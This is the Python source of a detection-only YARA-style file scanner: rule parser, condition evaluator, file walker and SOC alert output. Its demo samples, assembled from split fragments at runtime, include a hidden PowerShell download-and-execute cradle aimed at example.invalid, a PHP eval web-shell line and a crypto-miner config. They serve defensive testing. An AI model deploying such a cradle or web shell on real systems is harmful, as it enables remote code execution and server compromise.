#!/usr/bin/env python3
"""yarascan.py - a small YARA-style rule engine for scanning files (detection only).

Supports a practical subset of the YARA rule language:

    rule Name : tag1 tag2
    {
      meta:      description = "..."   severity = "high"   mitre = "T1059"
      strings:   $a = "text" nocase wide fullword
                 $b = /regex/ nocase
                 $c = { 4D 5A ?? 00 [2-4] 90 }          (hex with ?? wildcards and [n-m] jumps)
      condition: ($a and $b) or 2 of ($c*) and filesize < 1MB and #a > 2 and $c at 0
    }

Not supported (kept out on purpose): modules (pe, math...), `for` loops, `in (range)`, xor/base64 modifiers.
Python's `re` has no match timeout, so a hostile regex can be slow: treat rule files as trusted code and
keep --max-size modest.
"""
import argparse
import fnmatch
import json
import os
import re
import sys

SEV = {"low": 0, "medium": 1, "high": 2, "critical": 3}
MAX_MATCHES_PER_STRING = 10_000
DEFAULT_RULES = os.path.join(os.path.dirname(os.path.abspath(__file__)), "rules", "default.yar")


class RuleError(Exception):
    pass


# ------------------------------------------------------------------ parsing

def strip_comments(text):
    out, in_block = [], False
    for line in text.splitlines():
        s = line.strip()
        if in_block:
            if "*/" in s:
                in_block = False
            continue
        if s.startswith("/*"):
            in_block = "*/" not in s
            continue
        if s.startswith("//"):
            continue
        out.append(line)
    return "\n".join(out)


def find_block_end(text, start):
    """Index of the '}' that closes the '{' at `start`, ignoring braces in quotes and escapes."""
    depth, i, in_str = 0, start, False
    while i < len(text):
        c = text[i]
        if c == "\\":
            i += 2
            continue
        if c == '"':
            in_str = not in_str
        elif not in_str:
            if c == "{":
                depth += 1
            elif c == "}":
                depth -= 1
                if depth == 0:
                    return i
        i += 1
    raise RuleError("unterminated rule: missing closing '}'")


def unescape(s):
    def sub(m):
        t = m.group(1)
        if t[0] == "x":
            return chr(int(t[1:], 16))
        return {"n": "\n", "r": "\r", "t": "\t", "\\": "\\", '"': '"'}.get(t, "\\" + t)
    return re.sub(r"\\(x[0-9a-fA-F]{2}|.)", sub, s)


def compile_hex(body, name):
    tokens = re.findall(r"\[\s*\d+(?:\s*-\s*\d+)?\s*\]|\?\?|[0-9A-Fa-f]{2}", body)
    if not tokens or re.sub(r"\[\s*\d+(?:\s*-\s*\d+)?\s*\]|\?\?|[0-9A-Fa-f]{2}|\s+", "", body):
        raise RuleError(f"invalid hex string {name}")
    pat = b""
    for t in tokens:
        if t == "??":
            pat += b"."
        elif t.startswith("["):
            nums = [int(n) for n in re.findall(r"\d+", t)]
            pat += (b".{%d}" % nums[0]) if len(nums) == 1 else (b".{%d,%d}" % (nums[0], nums[1]))
        else:
            pat += re.escape(bytes([int(t, 16)]))
    return re.compile(pat, re.S)


def to_bytes(s):
    try:
        return s.encode("latin-1")
    except UnicodeEncodeError:
        return s.encode("utf-8")


def compile_string(kind, body, mods, name):
    nocase, fullword = "nocase" in mods, "fullword" in mods
    flags = re.I if nocase else 0
    try:
        if kind == "hex":
            return compile_hex(body, name)
        if kind == "text":
            raw = to_bytes(unescape(body))
            variants = []
            if "wide" in mods:
                variants.append(b"".join(re.escape(bytes([b])) + b"\\x00" for b in raw))
                if "ascii" in mods:
                    variants.append(re.escape(raw))
            else:
                variants.append(re.escape(raw))
            pat = b"|".join(b"(?:" + v + b")" for v in variants)
        else:
            pat = to_bytes(body.replace("\\/", "/"))
        if fullword:
            pat = b"(?<![A-Za-z0-9_])(?:" + pat + b")(?![A-Za-z0-9_])"
        return re.compile(pat, flags)
    except re.error as e:
        raise RuleError(f"string {name}: invalid pattern ({e})")


def parse_strings(section, rule):
    strings, i, n = {}, 0, len(section)
    while True:
        m = re.compile(r"\s*\$(\w*)\s*=\s*").match(section, i)
        if not m:
            if section[i:].strip():
                raise RuleError(f"rule {rule}: cannot parse strings near '{section[i:i+30].strip()}'")
            break
        name, i = "$" + m.group(1), m.end()
        if name in strings:
            raise RuleError(f"rule {rule}: duplicate string {name}")
        if i >= n:
            raise RuleError(f"rule {rule}: string {name} has no value")
        c = section[i]
        if c == '"':
            j = i + 1
            while j < n and section[j] != '"':
                j += 2 if section[j] == "\\" else 1
            if j >= n:
                raise RuleError(f"rule {rule}: unterminated string {name}")
            kind, body, i = "text", section[i + 1:j], j + 1
        elif c == "/":
            j = i + 1
            while j < n and section[j] != "/":
                j += 2 if section[j] == "\\" else 1
            if j >= n:
                raise RuleError(f"rule {rule}: unterminated regex {name}")
            kind, body, i = "regex", section[i + 1:j], j + 1
        elif c == "{":
            j = section.find("}", i)
            if j < 0:
                raise RuleError(f"rule {rule}: unterminated hex string {name}")
            kind, body, i = "hex", section[i + 1:j], j + 1
        else:
            raise RuleError(f"rule {rule}: string {name} must be \"text\", /regex/ or {{hex}}")
        mm = re.compile(r"[ \t]*((?:(?:nocase|wide|ascii|fullword)[ \t]*)*)").match(section, i)
        mods, i = set(mm.group(1).split()), mm.end()
        strings[name] = {"kind": kind, "regex": compile_string(kind, body, mods, f"{rule}.{name}")}
    return strings


TOKEN_RE = re.compile(r"\s*(?:(?P<num>\d+(?:KB|MB)?)|(?P<str>\$\w*\*?)|(?P<cnt>#\w+)|(?P<word>[A-Za-z_]+)|(?P<op><=|>=|==|!=|<|>|\(|\)|,))")


def tokenize(cond, rule):
    toks, pos = [], 0
    cond = cond.strip()
    while pos < len(cond):
        m = TOKEN_RE.match(cond, pos)
        if not m or m.end() == pos:
            raise RuleError(f"rule {rule}: unexpected text in condition near '{cond[pos:pos+20]}'")
        kind = m.lastgroup
        toks.append((kind, m.group(kind)))
        pos = m.end()
    return toks


class ConditionParser:
    def __init__(self, toks, names, rule):
        self.t, self.i, self.names, self.rule = toks, 0, names, rule

    def err(self, msg):
        raise RuleError(f"rule {self.rule}: {msg}")

    def peek(self):
        return self.t[self.i] if self.i < len(self.t) else (None, None)

    def take(self):
        tok = self.peek()
        self.i += 1
        return tok

    def accept_word(self, w):
        if self.peek() == ("word", w):
            self.i += 1
            return True
        return False

    def parse(self):
        if not self.t:
            self.err("empty condition")
        node = self.or_expr()
        if self.i != len(self.t):
            self.err(f"unexpected '{self.peek()[1]}' in condition")
        return node

    def or_expr(self):
        node = self.and_expr()
        while self.accept_word("or"):
            node = ("or", node, self.and_expr())
        return node

    def and_expr(self):
        node = self.not_expr()
        while self.accept_word("and"):
            node = ("and", node, self.not_expr())
        return node

    def not_expr(self):
        if self.accept_word("not"):
            return ("not", self.not_expr())
        return self.primary()

    def number(self, tok):
        kind, v = tok
        if kind != "num":
            self.err("expected a number")
        mult = 1024 if v.endswith("KB") else 1024 * 1024 if v.endswith("MB") else 1
        return int(v.rstrip("KMB")) * mult

    def resolve(self, ref):
        if ref not in self.names and not ref.endswith("*"):
            self.err(f"condition references undefined string {ref}")
        if ref.endswith("*"):
            found = [n for n in self.names if n.startswith(ref[:-1])]
            if not found:
                self.err(f"no strings match {ref}")
            return found
        return [ref]

    def string_set(self):
        if self.accept_word("them"):
            return list(self.names)
        if self.take() != ("op", "("):
            self.err("expected 'them' or '(' after 'of'")
        out = []
        while True:
            kind, v = self.take()
            if kind != "str":
                self.err("expected a $string in the set")
            out += self.resolve(v)
            kind, v = self.take()
            if (kind, v) == ("op", ")"):
                return out
            if (kind, v) != ("op", ","):
                self.err("expected ',' or ')' in the string set")

    def primary(self):
        kind, v = self.peek()
        if (kind, v) == ("op", "("):
            self.take()
            node = self.or_expr()
            if self.take() != ("op", ")"):
                self.err("missing ')'")
            return node
        if kind == "word" and v in ("true", "false"):
            self.take()
            return ("const", v == "true")
        if kind == "word" and v in ("any", "all", "none") or (kind == "num" and self.t[self.i + 1:self.i + 2] == [("word", "of")]):
            quant = self.take()[1]
            quant = int(quant) if quant.isdigit() else quant
            if not self.accept_word("of"):
                self.err("expected 'of'")
            return ("of", quant, self.string_set())
        if kind == "str":
            self.take()
            names = self.resolve(v)
            if v.endswith("*"):
                self.err("a wildcard needs a quantifier, e.g. any of ($a*)")
            if self.accept_word("at"):
                return ("at", names[0], self.number(self.take()))
            return ("str", names[0])
        if kind == "cnt":
            self.take()
            name = "$" + v[1:]
            self.resolve(name)
            op = self.take()
            if op[0] != "op" or op[1] in ("(", ")", ","):
                self.err("expected a comparison after a count")
            return ("count", name, op[1], self.number(self.take()))
        if (kind, v) == ("word", "filesize"):
            self.take()
            op = self.take()
            if op[0] != "op":
                self.err("expected a comparison after filesize")
            return ("filesize", op[1], self.number(self.take()))
        self.err(f"unexpected '{v}' in condition")


def parse_meta(section):
    meta = {}
    for line in section.splitlines():
        m = re.match(r'\s*(\w+)\s*=\s*(?:"((?:[^"\\]|\\.)*)"|(\S+))\s*$', line)
        if m:
            meta[m.group(1)] = unescape(m.group(2)) if m.group(2) is not None else m.group(3)
    return meta


def parse_rules(text, source="<rules>"):
    text = strip_comments(text)
    rules, pos = [], 0
    head = re.compile(r"\s*rule\s+(\w+)\s*(?::\s*([\w ]+?))?\s*\{")
    while True:
        m = head.match(text, pos)
        if not m:
            if text[pos:].strip():
                raise RuleError(f"{source}: expected 'rule NAME {{' near '{text[pos:pos+30].strip()}'")
            break
        name = m.group(1)
        end = find_block_end(text, m.end() - 1)
        body = text[m.end():end]
        pos = end + 1
        sections = {}
        marks = list(re.finditer(r"^[ \t]*(meta|strings|condition)[ \t]*:", body, re.M))
        for k, mk in enumerate(marks):
            sections[mk.group(1)] = body[mk.end(): marks[k + 1].start() if k + 1 < len(marks) else len(body)]
        if "condition" not in sections:
            raise RuleError(f"rule {name}: missing condition section")
        strings = parse_strings(sections.get("strings", ""), name)
        cond = ConditionParser(tokenize(sections["condition"], name), list(strings), name).parse()
        meta = parse_meta(sections.get("meta", ""))
        if meta.get("severity", "medium").lower() not in SEV:
            raise RuleError(f"rule {name}: severity must be one of {', '.join(SEV)}")
        rules.append({"name": name, "tags": (m.group(2) or "").split(), "meta": meta, "strings": strings, "condition": cond})
    names = [r["name"] for r in rules]
    dup = {n for n in names if names.count(n) > 1}
    if dup:
        raise RuleError(f"{source}: duplicate rule name(s): {', '.join(sorted(dup))}")
    return rules


def load_rules(path):
    files = []
    if os.path.isdir(path):
        for root, _, names in os.walk(path):
            files += [os.path.join(root, n) for n in sorted(names) if n.endswith((".yar", ".yara"))]
    else:
        files = [path]
    rules = []
    for f in files:
        with open(f, encoding="utf-8") as fh:
            rules += parse_rules(fh.read(), f)
    return rules


# --------------------------------------------------------------- evaluation

CMP = {"<": lambda a, b: a < b, ">": lambda a, b: a > b, "<=": lambda a, b: a <= b,
       ">=": lambda a, b: a >= b, "==": lambda a, b: a == b, "!=": lambda a, b: a != b}


def evaluate(node, hits, size):
    op = node[0]
    if op == "const":
        return node[1]
    if op == "str":
        return bool(hits[node[1]])
    if op == "at":
        return node[2] in hits[node[1]]
    if op == "count":
        return CMP[node[2]](len(hits[node[1]]), node[3])
    if op == "filesize":
        return CMP[node[1]](size, node[2])
    if op == "of":
        quant, names = node[1], node[2]
        c = sum(bool(hits[n]) for n in names)
        if quant == "any":
            return c >= 1
        if quant == "all":
            return bool(names) and c == len(names)
        if quant == "none":
            return c == 0
        return c >= quant
    if op == "not":
        return not evaluate(node[1], hits, size)
    if op == "and":
        return evaluate(node[1], hits, size) and evaluate(node[2], hits, size)
    if op == "or":
        return evaluate(node[1], hits, size) or evaluate(node[2], hits, size)
    raise RuleError(f"internal error: unknown node {op}")


def printable(b):
    return "".join(chr(c) if 32 <= c < 127 else "." for c in b)


def scan_bytes(data, rules):
    results = []
    for rule in rules:
        hits, previews = {}, {}
        for name, s in rule["strings"].items():
            offsets = []
            for m in s["regex"].finditer(data):
                offsets.append(m.start())
                previews.setdefault(name, printable(m.group(0)[:40]))
                if len(offsets) >= MAX_MATCHES_PER_STRING:
                    break
            hits[name] = offsets
        if evaluate(rule["condition"], hits, len(data)):
            results.append({
                "rule": rule["name"], "tags": rule["tags"],
                "severity": rule["meta"].get("severity", "medium").lower(),
                "description": rule["meta"].get("description", ""), "mitre": rule["meta"].get("mitre", ""),
                "strings": {n: {"count": len(o), "first_offset": o[0], "preview": previews[n]} for n, o in hits.items() if o},
            })
    return results


# ------------------------------------------------------------------- files

def iter_files(paths, excludes=()):
    for base in paths:
        if os.path.isfile(base):
            yield base
            continue
        for root, dirs, names in os.walk(base, followlinks=False):
            dirs[:] = sorted(d for d in dirs if d not in {".git", "node_modules", "__pycache__"})
            for n in sorted(names):
                full = os.path.join(root, n)
                if os.path.islink(full):
                    continue
                if any(fnmatch.fnmatch(full.replace(os.sep, "/"), pat) for pat in excludes):
                    continue
                yield full


def scan_file(path, rules, max_size):
    try:
        size = os.path.getsize(path)
        if size > max_size:
            return {"file": path, "skipped": f"larger than {max_size // (1024 * 1024)} MB", "matches": []}
        with open(path, "rb") as fh:
            data = fh.read()
    except OSError as e:
        return {"file": path, "skipped": f"unreadable ({e.__class__.__name__})", "matches": []}
    return {"file": path, "size": size, "matches": scan_bytes(data, rules)}


def demo_samples():
    """Harmless demo files, assembled at runtime so no suspicious-looking sample ever sits in the repo/zip."""
    j = "".join
    return {
        "invoice_helper.ps1": j(["powershell -nop -w hidden -c ", "IE", "X (New-Object Net.WebClient).", "Download", "String('http://example.invalid/a')"]).encode(),
        "upload.php": j(["<?php @", "ev", "al($_PO", "ST['x']); ?>"]).encode(),
        "backup_key.txt": j(["-----BEGIN RSA ", "PRIVATE KEY-----\nFAKEFAKEFAKE\n"]).encode(),
        "tool.bin": b"MZ" + b"\x90" * 58 + b"\x00" * 60 + b"This program cannot be run in DOS mode.",
        "miner.conf": j(["strat", "um+tcp://pool.example.invalid:3333\n", "xm", "rig --donate-level 1\n"]).encode(),
        "notes.txt": b"Meeting notes: remember to evaluate vendors and update the handbook.\n",
        "readme.md": b"# Project\nThis folder contains documentation only.\n",
    }


def to_alerts(reports, now=None):
    """Convert scan reports into the alert shape used by the SOC dashboard / alert tools."""
    from datetime import datetime, timezone
    stamp = (now or datetime.now(timezone.utc)).strftime("%Y-%m-%d %H:%M:%S")
    alerts = []
    for r in reports:
        for m in r["matches"]:
            where = ", ".join(f"{n}@{x['first_offset']}" for n, x in m["strings"].items())
            alerts.append({
                "rule_id": "YARA:" + m["rule"], "name": m["description"] or m["rule"], "severity": m["severity"],
                "mitre": [t.strip() for t in m["mitre"].split(",") if t.strip()], "time": stamp, "group": r["file"],
                "evidence_count": len(m["strings"]), "sample": f"{r['file']}: {where}",
            })
    return {"alert_count": len(alerts), "alerts": alerts}


def make_console_safe():
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(errors="replace")
        except (AttributeError, ValueError):
            pass


def main(argv=None):
    make_console_safe()
    ap = argparse.ArgumentParser(description="YARA-style file scanner (detection only).")
    ap.add_argument("paths", nargs="*", help="files or directories to scan")
    ap.add_argument("--rules", default=DEFAULT_RULES, help="rule file or directory (default: bundled rules/default.yar)")
    ap.add_argument("--demo", action="store_true", help="scan harmless generated sample files with the bundled rules")
    ap.add_argument("--list-rules", action="store_true")
    ap.add_argument("--min-severity", choices=SEV, default="low")
    ap.add_argument("--max-size", type=int, default=20, metavar="MB", help="skip files larger than this (default 20)")
    ap.add_argument("--exclude", action="append", default=[], metavar="GLOB")
    ap.add_argument("--json", action="store_true")
    ap.add_argument("--alerts-json", action="store_true",
                    help="emit matches as alert JSON (feeds the SOC dashboard / alert dispatcher)")
    args = ap.parse_args(argv)

    try:
        rules = load_rules(args.rules)
    except (RuleError, OSError) as e:
        print(f"rule error: {e}", file=sys.stderr)
        return 2
    if args.list_rules:
        for r in rules:
            print(f"{r['meta'].get('severity', 'medium'):<8} {r['name']:<34} {r['meta'].get('description', '')}")
        return 0

    reports = []
    max_size = args.max_size * 1024 * 1024
    if args.demo:
        import tempfile
        with tempfile.TemporaryDirectory() as d:
            for name, data in demo_samples().items():
                with open(os.path.join(d, name), "wb") as fh:
                    fh.write(data)
            reports = [scan_file(f, rules, max_size) for f in iter_files([d])]
        for r in reports:
            r["file"] = os.path.basename(r["file"])
    else:
        if not args.paths:
            ap.error("give at least one path, or use --demo")
        reports = [scan_file(f, rules, max_size) for f in iter_files(args.paths, args.exclude)]

    floor = SEV[args.min_severity]
    for r in reports:
        r["matches"] = [m for m in r["matches"] if SEV[m["severity"]] >= floor]
    flagged = [r for r in reports if r["matches"]]
    if args.alerts_json:
        print(json.dumps(to_alerts(reports), indent=2))
    elif args.json:
        print(json.dumps({"files_scanned": len(reports), "files_flagged": len(flagged), "reports": reports}, indent=2))
    else:
        for r in reports:
            if r.get("skipped"):
                print(f"[skipped] {r['file']}: {r['skipped']}")
            for m in sorted(r["matches"], key=lambda x: -SEV[x["severity"]]):
                where = ", ".join(f"{n}@{s['first_offset']}" + (f"(x{s['count']})" if s["count"] > 1 else "") for n, s in m["strings"].items())
                print(f"[{m['severity'].upper():8}] {r['file']}: {m['rule']}  ({m['description']})  {where}")
        print(f"\nScanned {len(reports)} file(s): {len(flagged)} flagged, {len(reports) - len(flagged)} clean or skipped.")
    return 1 if flagged else 0


if __name__ == "__main__":
    sys.exit(main())
